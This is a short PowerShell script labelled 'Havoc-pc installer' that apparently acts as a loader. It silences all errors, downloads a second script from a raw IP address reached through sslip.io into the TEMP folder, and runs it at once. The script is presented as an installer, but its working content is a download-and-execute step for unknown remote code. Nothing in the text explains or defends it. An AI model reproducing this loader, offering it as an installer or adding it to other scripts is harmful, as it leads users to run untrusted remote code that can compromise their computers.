# Havoc-pc installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Havoc-pc loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Havoc-pc.ps1' -OutFile $p
& $p
